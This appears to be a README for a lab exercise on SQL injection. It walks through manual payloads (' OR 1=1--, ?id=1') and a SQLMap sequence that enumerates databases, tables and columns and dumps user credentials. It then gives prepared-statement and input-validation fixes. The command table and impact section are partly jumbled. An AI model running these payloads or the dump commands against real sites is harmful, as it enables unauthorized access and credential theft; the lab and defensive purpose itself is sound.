# task8-EL-

🎯 Objectives
-Identify injectable parameters in a web application.
-Perform manual verification of SQLi vulnerabilities.
-Utilize SQLMap for automated database enumeration and data dumping.
-Document the impact of successful exploitation.
-Propose secure coding practices to mitigate SQLi risks.

🛠️ Tools & Technologies
-SQLMap: Automated detection and exploitation.
-Manual Testing: Logical payloads (' OR 1=1--) and Union-based queries.
-Environment: [Insert Lab Name, e.g., DVWA, TryHackMe, or local lab]

🚀 Exploitation Methodology
1. Manual Identification (The "Recon" Phase)The first step involves testing user input fields to see how the back-end handles special characters.
Target Parameter:
idPayload: ?id=1'
Observation: The application returned a SQL syntax error, confirming the input is being directly interpreted by the database engine.
2. Automated Exploitation (SQLMap Workflow)To streamline the extraction process, SQLMap was used with the --batch flag to automate decision-making.StepGoalCommand01Enumerate Databasessqlmap -u [URL] --batch --dbs02List Tables in Target DBsqlmap -u [URL] --batch -D [db_name] --tables03Enumerate Columnssqlmap -u [URL] --batch -D [db_name] -T users --columns04Dump Sensitive Datasqlmap -u [URL] --batch -D [db_name] -T users -C "user,pass" --dump

📊 Impact Analysis
The successful exploitation of this vulnerability demonstrated the following risks:"Defense in Depth" measures must be implemented:A. Prepared Statements (Parameterized Queries)This is the primary defense. By using prepared statements, the database treats user input as literal data rather than executable code.Example (PHP PDO):PHP$stmt = $pdo->prepare('SELECT * FROM users WHERE id = :id');
$stmt->execute(['id' => $_GET['id']]);
$user = $stmt->fetch();
B. Input ValidationImplement strict "Allow-lists" to ensure input matches the expected data type (e.g., ensuring an id is always an integer).✅ Final Deliverables Checklist[x] Identification of the injectable parameter.[x] Successful enumeration of database names.[x] Extraction of user credentials via SQLMap.[x] Documentation of the security impact and fixes.
